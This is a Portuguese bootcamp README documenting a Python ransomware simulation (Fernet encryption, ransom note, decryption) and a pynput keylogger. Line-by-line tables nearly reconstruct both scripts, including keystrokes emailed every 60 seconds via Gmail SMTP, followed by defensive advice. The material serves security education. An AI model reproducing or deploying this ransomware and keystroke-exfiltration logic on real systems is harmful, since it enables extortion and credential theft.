# dio-projeto-ransoware-keylogger
Repositório dedicado a registrar os conhecimentos práticos sobre malwares adquiridos no Bootcamp de Cibersegurança da DIO em parceria com o Santander.

# Estudos Práticos em Cibersegurança: Simulações de Ransomware e Keylogger

Documentação de projetos práticos desenvolvidos para fins de **estudo em cibersegurança**, demonstrando de forma controlada o funcionamento de um **ransomware** (com script de descriptografia) e de um **keylogger** em Python, além das principais medidas de defesa contra esse tipo de ameaça.

> **⚠️ Aviso Ético e Educacional**
> Este repositório tem finalidade **estritamente educacional e defensiva**. Os testes foram realizados em ambiente local isolado (`test_files` com arquivos fictícios e credenciais de exemplo). Por boas práticas de segurança, **os códigos executáveis (`.py`) e chaves (`.key`) não foram publicados** — apenas a documentação técnica e os prints dos estudos.

---

## Sumário

- [Objetivo](#objetivo)
- [Tecnologias Utilizadas](#tecnologias-utilizadas)
- [Parte 1: Simulação de Ransomware](#parte-1-simulação-de-ransomware)
  - [Criptografia](#criptografia)
  - [Descriptografia](#descriptografia)
  - [Prints do Ransomware](#prints-do-ransomware)
- [Parte 2: Simulação de Keylogger](#parte-2-simulação-de-keylogger)
  - [Explicação do Código](#explicação-do-código)
  - [Prints do Keylogger](#prints-do-keylogger)
- [Medidas de Defesa e Prevenção](#medidas-de-defesa-e-prevenção)
- [Aprendizados](#aprendizados)

---

## Objetivo

Compreender, sob a ótica defensiva:
- Compreender o funcionamento prático de Ransomware e Keylogger;
- Identificar como esses malwares exploram vulnerabilidades e brechas humanas;
- Programar scripts simples em Python simulando ataques reais em ambiente controlado;
- Refletir sobre estratégias de defesa e prevenção contra malwares;
- Documentar os experimentos e utilizar o GitHub como portfólio técnico.

---

## Tecnologias Utilizadas

- **Python 3**
- **`cryptography` (`Fernet`)** — criptografia e descriptografia simétrica
- **`os`** — navegação em pastas e caminhos de arquivos
- **`pynput`** — monitoramento de eventos de teclado
- **`smtplib` e `email.mime.text.MIMEText`** — montagem e envio de e-mails via SMTP
- **`threading.Timer`** — agendamento periódico de execução

---

## Parte 1: Simulação de Ransomware

O estudo foi dividido em dois scripts : um para criptografar os arquivos fictícios dentro da pasta `test_files` e gerar o aviso (`LEIA ISSO.TXT`), e outro para restaurá-los com a mesma chave.

### Criptografia

| Código | Função |
| :--- | :--- |
| `from cryptography.fernet import Fernet` | Importa a classe `Fernet`, usada para criptografia simétrica (a mesma chave tranca e destranca). |
| `import os` | Importa ferramentas para navegar em pastas e montar caminhos de arquivos. |
| `def gerar_chave():`<br>`chave = Fernet.generate_key()` | Cria uma chave secreta aleatória. |
| `with open("chave.key", "wb") as chave_file:`<br>`chave_file.write(chave)` | Cria o arquivo `chave.key` e salva a chave em modo binário (`"wb"` = *write binary*). O `with` garante que o arquivo seja fechado ao final. |
| `def carregar_chave():`<br>`return open("chave.key", "rb").read()` | Abre `chave.key` em modo de leitura binária (`"rb"` = *read binary*) e retorna a chave salva. |
| `def criptografar_arquivo(arquivo, chave):`<br>`f = Fernet(chave)` | Prepara o objeto `Fernet` configurado com a chave carregada. |
| `with open(arquivo, "rb") as file:`<br>`dados = file.read()` | Lê o conteúdo original do arquivo em bytes (funciona para texto, imagens, PDFs etc.). |
| `dados_encriptados = f.encrypt(dados)` | Embaralha os dados originais usando a chave. |
| `with open(arquivo, "wb") as file:`<br>`file.write(dados_encriptados)` | Sobrescreve o arquivo original com os dados criptografados. |
| `def encontrar_arquivos(diretorio):`<br>`for raiz, _, arquivos in os.walk(diretorio):` | Percorre a pasta informada e todas as subpastas dentro dela, listando os arquivos encontrados. |
| `caminho = os.path.join(raiz, nome)` | Junta o caminho da pasta com o nome do arquivo usando o separador correto do sistema operacional. |
| `if nome != "ransoware.py" and not nome.endswith(".key"):`<br>`lista.append(caminho)` | Ignora o próprio script e arquivos `.key` (evitando criptografar a própria chave) e adiciona os demais arquivos à lista. |
| `def criar_mensagem_resgate():`<br>`with open("LEIA ISSO.TXT", "w") as f:` | Cria um arquivo de texto com a mensagem simulada de resgate. |
| `def main():` | Executa o fluxo completo na ordem: gera a chave → carrega a chave → busca arquivos em `test_files` → criptografa um por um → cria `LEIA ISSO.TXT`. |
| `if __name__ == "__main__":`<br>`main()` | Garante que `main()` só rode quando o arquivo for executado diretamente. |

> **⚠️ Destaque do Aprendizado:** executar o script de criptografia duas vezes seguidas sobrescreve `chave.key` com uma chave nova e recriptografa os arquivos, tornando os dados originais irrecuperáveis.

### Descriptografia

| Código | Função |
| :--- | :--- |
| `from cryptography.fernet import Fernet`<br>`import os` | Importa as mesmas bibliotecas usadas na criptografia. |
| `def carregar_chave():`<br>`return open("chave.key", "rb").read()` | Carrega a **mesma chave** gerada anteriormente (não gera uma nova, pois outra chave não abriria os arquivos). |
| `def descriptografar_arquivo(arquivo, chave):`<br>`f = Fernet(chave)` | Prepara o objeto `Fernet` com a chave correta. |
| `with open(arquivo, "rb") as file:`<br>`dados = file.read()`<br>`dados_descriptografados = f.decrypt(dados)` | Lê os bytes criptografados e usa `f.decrypt()` para reverter a criptografia e recuperar os dados originais. |
| `with open(arquivo, "wb") as file:`<br>`file.write(dados_descriptografados)` | Sobrescreve o arquivo com o conteúdo restaurado. |
| `def encontrar_arquivos(diretorio):` | Percorre `test_files` e retorna os arquivos, ignorando `ransoware.py` e arquivos `.key`. |
| `def main():` | Carrega a chave → busca os arquivos em `test_files` → descriptografa cada um → exibe a mensagem de sucesso. |
| `if __name__ == "__main__":`<br>`main()` | Garante a execução principal apenas ao rodar o script diretamente. |

> **⚠️ Destaque do Aprendizado:** o `Fernet` valida a integridade dos dados. Se houver um arquivo não criptografado em `test_files` ou se o script rodar duas vezes, `f.decrypt()` dispara o erro `InvalidToken` e interrompe a execução.

### Prints do Ransomware

> *Nota de segurança: o conteúdo da chave `chave.key` foi omitido por boas práticas.*

**Código — Criptografia:**

![Código de criptografia](/img/codigo-criptografia.png)

**Resultado — Criptografia:**

![Resultado após a criptografia do arquivo senhas](/img/senhas-criptografados.png)

**Resultado — Criptografia:**

![Resultado após a criptografia do arquivo dados-confidenciais](img/dados-confidenciais-criptografados.png)


**Código — Descriptografia:**

![Código de descriptografia](img/codigo-descriptografia.png)

**Resultado — Descriptografia:**

![Resultado após a descriptografia do arquivo senhas](img/senhas-descriptografadas.png)

**Resultado — Descriptografia:**

![Resultado após a descriptografia do arquivo dados-confidenciais](img/dados-confidenciais-descriptografados.png)

---

## Parte 2: Simulação de Keylogger

O script monitora teclas pressionadas no teclado, armazena os caracteres temporariamente em memória e agenda o envio periódico por e-mail via SMTP utilizando credenciais fictícias.

### Explicação do Código

| Código | O que ele faz |
| :--- | :--- |
| `from pynput import keyboard` | Importa o módulo `keyboard` para monitorar teclas pressionadas. |
| `import smtplib`<br>`from email.mime.text import MIMEText` | Importa os recursos nativos do Python para montar e enviar e-mails via SMTP. |
| `from threading import Timer` | Importa `Timer`, usado para executar uma função novamente após um intervalo de tempo. |
| `log = ""` | Cria uma variável global vazia para acumular os caracteres digitados. |
| `EMAIL_ORIGEM`, `EMAIL_DESTINO`, `SENHA_EMAIL` | Define as credenciais de exemplo (fictícias) usadas no envio do e-mail. |
| `def enviar_email():`<br>`global log`<br>`if log:` | Verifica se existe algum texto capturado em `log` antes de tentar enviar. |
| `msg = MIMEText(log)`<br>`msg['SUBJECT'] = ...`<br>`msg['FROM'] = ...`<br>`msg['To'] = ...` | Monta o e-mail com o conteúdo acumulado em `log`, assunto, remetente e destinatário. |
| `server = smtplib.SMTP("smtp.gmail.com", 587)`<br>`server.starttls()` | Abre a conexão com o servidor SMTP na porta `587` e ativa criptografia TLS (`starttls()`) para proteger a comunicação. |
| `server.login(EMAIL_ORIGEM, SENHA_EMAIL)`<br>`server.send_message(msg)`<br>`server.quit()` | Autentica no servidor, envia o e-mail e encerra a conexão. |
| `except Exception as e:`<br>`print("Erro ao enviar", e)` | Captura erros de conexão ou login sem travar o programa, exibindo a mensagem no terminal. |
| `log = ""` | Limpa o texto acumulado após a tentativa de envio para não repetir os mesmos dados no próximo ciclo. |
| `Timer(60, enviar_email).start()` | Agenda a função `enviar_email` para rodar novamente daqui a **60 segundos**, criando um ciclo contínuo. |
| `def on_press(key):`<br>`global log` | Função chamada automaticamente toda vez que uma tecla é pressionada. |
| `try:`<br>`log += key.char` | Para teclas comuns (letras, números, símbolos), adiciona o caractere diretamente em `log`. |
| `except AttributeError:` | Teclas especiais (como Espaço, Enter, Shift) não possuem `.char`, então o código entra neste bloco para tratá-las. |
| `if key == keyboard.Key.space:`<br>`log += " "` | Substitui a tecla Espaço por `" "` no registro. |
| `elif key == keyboard.Key.enter:`<br>`log += "\n"` | Substitui a tecla Enter por uma quebra de linha (`\n`). |
| `elif keyboard.Key.backspace:`<br>`log += "[<]"` | Registra `[<]` para a tecla de apagar. *(Veja a observação técnica abaixo.)* |
| `else: pass` | Intenção de ignorar outras teclas especiais (Ctrl, Shift etc.). |
| `with keyboard.Listener(on_press=on_press) as listener:` | Inicia o ouvinte do teclado, ligando cada tecla pressionada à função `on_press`. |
| `enviar_email()`<br>`listener.join()` | Inicia o ciclo de envio automático e mantém o programa em execução ouvindo o teclado. |

> **📝 Observação técnica:** na linha `elif keyboard.Key.backspace:`, faltou a comparação `key ==`. Do jeito atual, como `keyboard.Key.backspace` sozinho é sempre avaliado como verdadeiro, qualquer tecla especial além de Espaço e Enter acaba registrando `[<]` em vez de cair no `else: pass`.

### Prints do Keylogger

**Código:**

![Código do keylogger](img/codigo-keylogger.png)

**Resultado:**

![Resultado do teste do keylogger](img/resultado-keylogger-email.png)

---

## Medidas de Defesa e Prevenção


- **Backups frequentes e isolados (offline):** permitem restaurar os arquivos sem depender da chave de descriptografia.
- **Conscientização do usuário:** desconfiar sempre de anexos, links e arquivos executáveis de origem desconhecida.
- **Autenticação em dois fatores (2FA):** ajuda a proteger contas mesmo que uma senha seja capturada.
- **Utilizar ambientes isolados para testes:** evitando que scripts maliciosos possam impactar os arquivos pessoais, senhas ou rede.
- **Monitoramento de processos e rede:** ajuda a identificar programas desconhecidos em segundo plano ou conexões SMTP suspeitas.
- **Antivírus e firewall atualizados:** auxiliam na detecção e no bloqueio de comportamentos maliciosos.

---

## Aprendizados

Neste módulo específico do Bootcamp, foi possível entender, na prática, como o sequestro de arquivos realmente funciona por meio da criptografia. Além disso, este tópico amplia ainda mais nossa visão sobre a variedade de formas com que os atacantes operam para ter sucesso em seus ataques, sempre explorando — parafraseando a instrutora do curso — o elo mais fraco do processo de segurança da informação: o usuário.
